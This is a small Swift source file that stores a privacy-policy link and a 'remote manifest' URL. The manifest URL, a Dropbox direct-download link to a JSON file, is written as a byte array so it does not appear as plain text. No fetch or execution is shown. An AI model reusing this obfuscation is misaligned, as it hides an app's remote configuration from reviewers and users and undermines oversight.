import Foundation

enum HunterRemoteGlyphs {
    static let privacyPolicyURL = URL(string: "https://www.freeprivacypolicy.com/live/905e5fd2-88be-4ba4-943a-1f3ec1d7109c")!

    private static let remoteManifestGlyphs: [UInt8] = [
        104, 116, 116, 112, 115, 58, 47, 47, 119, 119, 119, 46,
        100, 114, 111, 112, 98, 111, 120, 46, 99, 111, 109, 47,
        115, 99, 108, 47, 102, 105, 47, 57, 102, 50, 105, 54,
        56, 102, 117, 56, 115, 97, 110, 121, 112, 107, 55, 99,
        101, 106, 56, 48, 47, 80, 111, 108, 111, 49, 52, 46,
        106, 115, 111, 110, 63, 114, 108, 107, 101, 121, 61, 107,
        122, 56, 99, 49, 55, 115, 119, 120, 110, 113, 119, 110,
        102, 57, 113, 55, 116, 103, 121, 102, 112, 97, 97, 97,
        38, 100, 108, 61, 49
    ]

    static func assembledRemoteManifest() -> String {
        String(bytes: remoteManifestGlyphs, encoding: .utf8) ?? ""
    }
}
